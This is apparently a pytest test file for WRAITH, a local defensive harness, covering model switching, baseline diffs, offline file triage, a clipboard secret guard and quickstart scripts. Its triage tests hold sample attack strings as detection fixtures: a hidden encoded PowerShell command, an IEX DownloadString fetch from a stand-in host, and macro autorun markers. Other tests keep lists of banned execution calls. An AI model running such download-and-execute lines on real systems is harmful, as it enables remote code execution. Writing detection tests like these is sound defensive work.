"""WRAITH V3.1 CAT Harness feature pass: model switcher, baseline diff, offline triage,
opt-in clipboard guard, and quickstart scripts. All offline and headless."""

from __future__ import annotations

import hashlib
import io
import json
import os
import re
import struct
import subprocess
import sys
from contextlib import redirect_stderr, redirect_stdout
from pathlib import Path

import pytest

from wraith import clipboard_guard, modelswitch, triage
from wraith.cat import baseline_diff
from wraith.cli import main
from wraith.errors import WraithError

ROOT = Path(__file__).resolve().parents[1]


def run_cli(*args: str) -> tuple[int, str, str]:
    out, err = io.StringIO(), io.StringIO()
    with redirect_stdout(out), redirect_stderr(err):
        code = main(list(args))
    return code, out.getvalue(), err.getvalue()


@pytest.fixture
def data(home):
    code, _out, err = run_cli("--home", str(home), "init")
    assert code == 0, err
    return home


def gguf(path: Path, payload: bytes = b"model") -> str:
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_bytes(b"GGUF" + payload)
    return hashlib.sha256(b"GGUF" + payload).hexdigest()


# -- 1. model switcher -------------------------------------------------------------
def test_model_scan_registers_with_computed_hash(data):
    digest = gguf(data / "ai" / "models" / "My Custom.gguf")
    preview = modelswitch.scan_models(data)
    assert preview["registered"] == [] and preview["pending"][0]["sha256"] == digest
    result = modelswitch.scan_models(data, trust=True)
    assert result["registered"][0]["sha256"] == digest
    listing = modelswitch.list_models(data)
    names = {row["name"]: row for row in listing["models"]}
    assert "my-custom" in names
    assert names["my-custom"]["sha256"] == digest
    assert names["my-custom"]["present"] is True
    assert listing["active_model"] == "general"
    assert listing["aliases"] == {"fast": "general"}
    again = modelswitch.scan_models(data)
    assert again["registered"][0]["status"] == "already registered"


def test_model_scan_skips_bad_magic_and_symlink_escape(data, tmp_path):
    folder = data / "ai" / "models"
    folder.mkdir(parents=True)
    (folder / "fake.gguf").write_bytes(b"NOPE")
    outside = tmp_path / "outside.gguf"
    gguf(outside)
    try:
        (folder / "escape.gguf").symlink_to(outside)
    except (OSError, NotImplementedError):
        pytest.skip("symlinks unavailable")
    result = modelswitch.scan_models(data)
    reasons = {row["file"]: row["reason"] for row in result["skipped"]}
    assert "bad magic" in reasons["fake.gguf"]
    assert "escape" in reasons["escape.gguf"]
    assert result["registered"] == []


def test_model_use_alias_and_unknown(data):
    result = modelswitch.use_model(data, "qwen15b")
    assert result["active_model"] == "qwen15b"
    assert modelswitch.use_model(data, "fast")["active_model"] == "general"
    with pytest.raises(WraithError):
        modelswitch.use_model(data, "nope")


def test_model_cli_list_scan_use(data):
    digest = gguf(data / "ai" / "models" / "extra.gguf")
    code, out, _ = run_cli("--home", str(data), "--json", "ai", "model", "scan", "--trust")
    assert code == 0 and digest in out
    code, out, _ = run_cli("--home", str(data), "--json", "ai", "model", "list")
    assert code == 0 and "extra" in json.loads(out)["models"].__repr__() or "extra" in out
    code, out, _ = run_cli("--home", str(data), "ai", "model", "use", "extra")
    assert code == 0 and "active model: extra" in out
    code, out, _ = run_cli("--home", str(data), "ai", "model", "use", "fast")
    assert code == 0 and "active model: general" in out


def test_console_model_commands_are_deterministic(data):
    from wraith.ai import router

    assert router.route("model list").kind == "model_cmd"
    assert router.route("model use qwen15b").args == {"action": "use", "name": "qwen15b"}
    assert router.route("model scan").args == {"action": "scan"}
    code, out, err = run_cli("--home", str(data), "console", "model", "use", "qwen15b")
    assert code == 0, err
    assert "active model: qwen15b" in out
    code, out, err = run_cli("--home", str(data), "console", "model", "list")
    assert code == 0 and "active model: qwen15b" in out


def test_console_model_use_unloads_engine(data):
    from wraith.ai.assistant import ask
    from wraith.core.lifecycle import WraithCore

    class Engine:
        def __init__(self, settings):
            self.settings = settings
            self.stopped = []

        def stop(self, *, reason=""):
            self.stopped.append(reason)
            return True

        def chat(self, *a, **k):
            raise AssertionError("model must not be called")

    with WraithCore.open(data) as core:
        engine = Engine(core.config.ai)
        answer = ask(core.home, engine, core.conn, "model use qwen15b")
    assert "active model: qwen15b" in answer.text
    assert engine.stopped == ["model switched"]


# -- 2. baseline diff ---------------------------------------------------------------
def collectors(startup, listeners, processes):
    return {
        "startup": lambda: (dict(startup), ""),
        "listeners": lambda: (dict(listeners), ""),
        "processes": lambda: (dict(processes), ""),
    }


def test_baseline_missing_fails_closed(data):
    result = baseline_diff.check_diff(data, collectors({}, {}, {}))
    assert result["ok"] is False and result["baseline_present"] is False
    assert "no baseline" in result["message"]
    code, out, _ = run_cli("--home", str(data), "diff", "check")
    assert code == 1 and "no baseline" in out


def test_baseline_diff_added_removed_changed(data):
    before = collectors({"run:a": "1", "run:b": "2"}, {"tcp:80": "x"}, {"p1": "p1", "p2": "p2"})
    saved = baseline_diff.save_baseline(data, before)
    assert Path(saved["baseline"]) == (data / "baselines" / "latest.json").resolve()
    after = collectors({"run:a": "9", "run:c": "3"}, {"tcp:80": "x"}, {"p1": "p1"})
    result = baseline_diff.check_diff(data, after)
    sections = result["sections"]
    assert [r["item"] for r in sections["startup"]["added"]] == ["run:c"]
    assert [r["item"] for r in sections["startup"]["removed"]] == ["run:b"]
    assert sections["startup"]["changed"] == [{"item": "run:a", "before": "1", "after": "9"}]
    assert sections["listeners"] == {"added": [], "removed": [], "changed": []}
    assert [r["item"] for r in sections["processes"]["removed"]] == ["p2"]
    assert result["total_changes"] == 4
    text = baseline_diff.render_diff(result)
    assert "run:c" in text and "p1 added" not in text


def test_baseline_path_is_contained(data, tmp_path):
    outside = tmp_path / "outside"
    outside.mkdir()
    try:
        (data / "baselines").symlink_to(outside, target_is_directory=True)
    except (OSError, NotImplementedError):
        pytest.skip("symlinks unavailable")
    with pytest.raises(WraithError):
        baseline_diff.save_baseline(data, collectors({}, {}, {}))
    assert not (outside / "latest.json").exists()


def test_baseline_scrubs_secrets(data):
    secret = "ghp_" + "a1B2c3D4e5" * 3
    baseline_diff.save_baseline(data, collectors({"run:x": "token=" + secret}, {}, {}))
    assert secret not in (data / "baselines" / "latest.json").read_text()


def test_diff_cli_json_and_console(data):
    code, out, err = run_cli("--home", str(data), "--json", "diff", "baseline")
    assert code == 0, err
    assert json.loads(out)["ok"] is True
    code, out, _ = run_cli("--home", str(data), "--json", "diff", "check")
    assert code == 0 and json.loads(out)["baseline_present"] is True
    from wraith.ai import router

    assert router.route("check diff").args["name"] == "check_diff"
    code, out, err = run_cli("--home", str(data), "console", "check", "diff")
    assert code == 0, err
    assert "check diff" in out
    from wraith.ai.console import ALL_READONLY_TOOL_NAMES, build_tool_call_gbnf, parse_grammar_tool_call

    assert "check_diff" in ALL_READONLY_TOOL_NAMES and "triage" in ALL_READONLY_TOOL_NAMES
    assert "check_diff" in build_tool_call_gbnf()
    assert parse_grammar_tool_call('{"name": "check_diff", "args": {}}')["name"] == "check_diff"


# -- 3. offline triage --------------------------------------------------------------
def make_pe(cert: bool) -> bytes:
    pe_off = 0x80
    dos = bytearray(b"MZ" + b"\x00" * (pe_off - 2))
    struct.pack_into("<I", dos, 0x3C, pe_off)
    coff = struct.pack("<HHIIIHH", 0x14C, 3, 0, 0, 0, 224, 0x102)
    opt = bytearray(224)
    struct.pack_into("<H", opt, 0, 0x10B)
    struct.pack_into("<I", opt, 92, 16)
    if cert:
        struct.pack_into("<II", opt, 96 + 32, 0x400, 0x200)
    return bytes(dos) + b"PE\x00\x00" + coff + bytes(opt)


def test_triage_plain_text_low(tmp_path):
    f = tmp_path / "notes.txt"
    f.write_text("hello world\n")
    result = triage.triage_file(f)
    assert result["risk"] == "LOW"
    assert result["sha256"] == hashlib.sha256(b"hello world\n").hexdigest()
    assert len(result["summary"]) == 3
    assert result["executed"] is False and result["offline"] is True


def test_triage_pe_disguised_as_pdf_is_high(tmp_path):
    f = tmp_path / "invoice.pdf"
    f.write_bytes(make_pe(cert=False))
    result = triage.triage_file(f)
    assert result["magic"] == "pe" and result["magic_mismatch"] is True
    assert result["risk"] == "HIGH"
    assert result["pe"]["authenticode_table_present"] is False
    signed = tmp_path / "tool.exe"
    signed.write_bytes(make_pe(cert=True))
    assert triage.triage_file(signed)["pe"]["authenticode_table_present"] is True
    assert triage.triage_file(signed)["pe"]["sections"] == 3


def test_triage_elf_disguised(tmp_path):
    f = tmp_path / "readme.txt"
    f.write_bytes(b"\x7fELF" + b"\x00" * 60)
    assert triage.triage_file(f)["risk"] == "HIGH"


def test_triage_suspicious_strings_and_urls(tmp_path):
    f = tmp_path / "update.ps1"
    f.write_text(
        "powershell -w hidden -enc SQBFAFgA\n"
        "IEX (New-Object Net.WebClient).DownloadString('https://example.invalid/a')\n"
        "cmd.exe /c whoami\n"
    )
    result = triage.triage_file(f)
    assert "Invoke-Expression" not in result["suspicious_strings"]
    assert "IEX" in result["suspicious_strings"]
    assert "DownloadString" in result["suspicious_strings"]
    assert "cmd.exe /c" in result["suspicious_strings"]
    assert "powershell hidden" in result["suspicious_strings"]
    assert result["urls"] == ["https://example.invalid/a'"] or result["urls"][0].startswith("https://example.invalid/a")
    assert result["risk"] == "HIGH"


def test_triage_macro_markers(tmp_path):
    f = tmp_path / "doc.doc"
    f.write_bytes(b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"AutoOpen WScript.Shell powershell -EncodedCommand AAAA")
    result = triage.triage_file(f)
    assert "AutoOpen" in result["suspicious_strings"]
    assert result["risk"] == "HIGH"


def test_triage_refuses_large_directory_and_escape(tmp_path):
    big = tmp_path / "big.bin"
    with open(big, "wb") as handle:
        handle.truncate(triage.MAX_TRIAGE_BYTES + 1)
    with pytest.raises(triage.TriageRefused):
        triage.triage_file(big)
    with pytest.raises(triage.TriageRefused):
        triage.triage_file(tmp_path)
    root = tmp_path / "root"
    root.mkdir()
    outside = tmp_path / "outside.txt"
    outside.write_text("x")
    link = root / "link.txt"
    try:
        link.symlink_to(outside)
    except (OSError, NotImplementedError):
        pytest.skip("symlinks unavailable")
    with pytest.raises(triage.TriageRefused):
        triage.triage_file(link, root=root)
    with pytest.raises(triage.TriageRefused):
        triage.triage_file("bad\x00name")
    with pytest.raises(triage.TriageRefused):
        triage.triage_file(root / ".." / "outside.txt", root=root)
    if hasattr(os, "mkfifo"):
        fifo = tmp_path / "pipe"
        os.mkfifo(fifo)
        with pytest.raises(triage.TriageRefused):
            triage.triage_file(fifo)


def test_triage_cli_and_console(data, tmp_path):
    f = tmp_path / "a.txt"
    f.write_text("ok")
    code, out, _ = run_cli("--home", str(data), "--json", "triage", str(f))
    assert code == 0 and json.loads(out)["risk"] == "LOW"
    code, out, _ = run_cli("--home", str(data), "triage", str(tmp_path / "missing.txt"))
    assert code == 2 and "refused" in out
    code, out, err = run_cli("--home", str(data), "console", "triage", str(f))
    assert code == 0, err
    assert "risk LOW" in out


def test_triage_has_no_network_or_execution_calls():
    source = (ROOT / "wraith" / "triage.py").read_text()
    for banned in ("subprocess", "import socket", "urllib", "http.client", "os.system", "shell=True"):
        assert banned not in source


# -- 4. clipboard guard -------------------------------------------------------------
SECRET = "ghp_" + "Z9y8X7w6V5" * 3


def test_guard_is_off_by_default():
    backend = clipboard_guard.InMemoryClipboardBackend(SECRET)
    guard = clipboard_guard.ClipboardGuard(backend)
    assert guard.enabled is False
    assert guard.poll() is None
    assert backend.read() == SECRET


def test_guard_detects_homoglyph_secret_without_leaking():
    u = SECRET[:1] + "\u04bb" + SECRET[2:]  # lookalike letter in place of h
    family = clipboard_guard.secret_family(u)
    assert family
    backend = clipboard_guard.InMemoryClipboardBackend(SECRET)
    guard = clipboard_guard.ClipboardGuard(backend, enabled=True)
    event = guard.poll()
    assert event["event"] == "secret_detected"
    assert event["value"] == "[REDACTED]"
    assert SECRET not in json.dumps(event) and SECRET not in json.dumps(guard.events)
    assert event["fingerprint"] == hashlib.sha256(SECRET.encode()).hexdigest()


def test_guard_clears_matching_secret_after_ttl_only():
    now = [1000.0]
    backend = clipboard_guard.InMemoryClipboardBackend(SECRET)
    guard = clipboard_guard.ClipboardGuard(backend, ttl=30, enabled=True, clock=lambda: now[0])
    assert guard.poll()["event"] == "secret_detected"
    now[0] += 29
    assert guard.poll() is None and backend.read() == SECRET
    now[0] += 1
    event = guard.poll()
    assert event["event"] == "cleared"
    assert backend.read() == ""


def test_guard_leaves_changed_clipboard_untouched():
    now = [0.0]
    backend = clipboard_guard.InMemoryClipboardBackend(SECRET)
    guard = clipboard_guard.ClipboardGuard(backend, ttl=5, enabled=True, clock=lambda: now[0])
    guard.poll()
    backend.write("shopping list")
    now[0] += 10
    event = guard.poll()
    assert event["event"] == "clipboard_changed_left_untouched"
    assert backend.read() == "shopping list"


def test_guard_ttl_validation_and_run_once():
    with pytest.raises(WraithError):
        clipboard_guard.check_ttl(0)
    now = [0.0]

    def sleep(seconds):
        now[0] += seconds

    backend = clipboard_guard.InMemoryClipboardBackend(SECRET)
    log = clipboard_guard.run_guard(backend, ttl=2, once=True, poll_seconds=1, sleep=sleep, clock=lambda: now[0])
    assert [e["event"] for e in log] == ["secret_detected", "cleared"]
    assert backend.read() == ""
    assert SECRET not in json.dumps(log)


def test_clipboard_cli_options_exist():
    with pytest.raises(SystemExit):
        run_cli("clipboard", "guard", "--help")
    import contextlib
    buf = io.StringIO()
    with contextlib.redirect_stdout(buf), pytest.raises(SystemExit):
        main(["clipboard", "guard", "--help"])
    out = buf.getvalue()
    code = 0
    assert "--ttl" in out and "--once" in out and "--duration" in out


# -- 5. quickstart + README ---------------------------------------------------------
def test_quickstart_scripts_and_readme():
    sh = (ROOT / "scripts" / "quickstart.sh").read_text()
    ps = (ROOT / "scripts" / "quickstart.ps1").read_text()
    assert subprocess.run(["bash", "-n", str(ROOT / "scripts" / "quickstart.sh")]).returncode == 0
    for text in (sh, ps):
        assert "74a4da8c9fdbcd15bd1f6d01d621410d31c6fc00986f5eb687824e7b93d7a9db" in text
        assert "6a1a2eb6d15622bf3c96857206351ba97e1af16c30d7a74ee38970e434e9407e" in text
        assert "idle_seconds" in text and "wraith.pth" in text
        assert "dry" in text.lower() and "skip" in text.lower()
    param_block = ps.split("param(", 1)[1].split("\n)", 1)[0]
    assert "$PSScriptRoot" not in param_block
    readme = (ROOT / "README.md").read_text()
    assert "CAT Harness" in readme and "scripts/quickstart.sh" in readme and "quickstart.ps1" in readme


def test_new_modules_have_no_shell_or_dynamic_execution():
    files = [
        "wraith/modelswitch.py", "wraith/triage.py", "wraith/clipboard_guard.py",
        "wraith/cat/baseline_diff.py", "wraith/cat/module_tools.py",
    ]
    for rel in files:
        source = (ROOT / rel).read_text()
        for banned in ("shell=True", "os.system", "os.popen", "pickle.loads", "eval(", "exec("):
            assert banned not in source, (rel, banned)
    for path in (ROOT / "wraith" / "ai").glob("*.py"):
        if path.name not in {"engine.py", "library.py"}:
            assert "subprocess" not in path.read_text(), path.name


def test_public_wording_in_added_files():
    terms = ["private " + "r&d", "red" + " team", "blue" + " team", "red" + " dawn", "/work" + "space/",
             "dobru" + "sky", "linc" + "oln"]
    leak = re.compile("|".join(re.escape(t) for t in terms), re.I)
    for rel in (
        "wraith/modelswitch.py", "wraith/triage.py", "wraith/clipboard_guard.py",
        "wraith/cat/baseline_diff.py", "wraith/cat/module_tools.py",
        "scripts/quickstart.sh", "scripts/quickstart.ps1",     ):
        assert not leak.search((ROOT / rel).read_text()), rel


# -- 0.5B prompt + deterministic shortcuts ------------------------------------------
def test_doctrine_lite_identity_without_fact_action_labels():
    lite = (ROOT / "wraith" / "ai" / "doctrine_lite.txt").read_text(encoding="utf-8")
    assert "You are WRAITH" in lite
    assert "CAT Harness" in lite
    assert "read-only" in lite
    assert "NEXT ACTION" not in lite
    assert "FACT:" not in lite
    assert "Za" + "ck" not in lite
    full = (ROOT / "wraith" / "ai" / "doctrine.txt").read_text(encoding="utf-8")
    assert "You are WRAITH" in full and "CAT Harness" in full
    assert "Za" + "ck" not in full


def test_identity_defense_and_slow_laptop_shortcuts_skip_the_model(data):
    from wraith.ai.assistant import ask
    from wraith.ai.router import route
    from wraith.core.lifecycle import WraithCore

    class Boom:
        settings = None

        def chat(self, *a, **k):
            raise AssertionError("model was called")

    cases = {
        "what is wraith": ("identity", "CAT Harness"),
        "Who are you?": ("identity", "check processes"),
        "arm": ("defense_guide", "Defense tab"),
        "disarm": ("defense_guide", "wraith defense disarm"),
        "lockdown": ("defense_guide", "Defense tab"),
        "speed up my laptop": ("laptop_slow", "Optimize tab"),
        "my laptop is slow": ("laptop_slow", "Top processes by RAM"),
    }
    with WraithCore.open(data) as core:
        engine = Boom()
        engine.settings = core.config.ai
        for question, (kind, needle) in cases.items():
            intent = route(question)
            assert intent is not None and intent.kind == kind, question
            answer = ask(core.home, engine, core.conn, question)
            assert answer.route == f"router:{kind}", (question, answer.route)
            assert needle in answer.text, (question, answer.text)
            assert "FACTION" not in answer.text and "FACTOR" not in answer.text
    assert route("optimize my laptop").kind == "laptop_slow"
    assert route("help").kind == "identity"
    assert route("what can you do").kind == "identity"
